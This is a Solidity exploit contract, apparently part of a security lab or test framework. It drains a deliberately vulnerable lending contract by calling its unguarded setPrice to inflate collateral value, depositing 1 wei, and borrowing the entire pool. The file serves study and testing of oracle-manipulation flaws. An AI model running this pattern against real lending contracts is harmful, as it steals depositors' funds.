// SPDX-License-Identifier: MIT
pragma solidity ^0.8.23;

import { AttackBase } from "../AttackBase.sol";

interface IVulnerableLending {
    function setPrice(uint256 _price) external;
    function deposit() external payable;
    function borrow(uint256 amount) external;
}

/// @title AttackLending
/// @notice Exploits the unprotected price oracle in VulnerableLending.
/// @dev Attack flow:
///   1. setPrice(type(uint256).max) — collateral value becomes astronomically large
///   2. deposit(1 wei)             — gives us minimal collateral
///   3. borrow(poolBalance)        — collateral check passes, drain entire pool
///
///   Math: collateralValue = (1 * type(uint256).max) / 1e18 ≈ 1.16e59
///         This vastly exceeds any realistic pool balance, so borrow always passes.
contract AttackLending is AttackBase {
    constructor(address attackRegistry) AttackBase(attackRegistry) {}

    /// @inheritdoc AttackBase
    function _attack(address target) internal override {
        // Manipulate the oracle — no access control on setPrice()
        IVulnerableLending(target).setPrice(type(uint256).max);

        // Deposit 1 wei to get a collateral entry (value is effectively infinite)
        IVulnerableLending(target).deposit{ value: 1 }();

        // Drain the full pool — collateral check passes due to manipulated price
        uint256 pool = address(target).balance;
        IVulnerableLending(target).borrow(pool);
    }
}
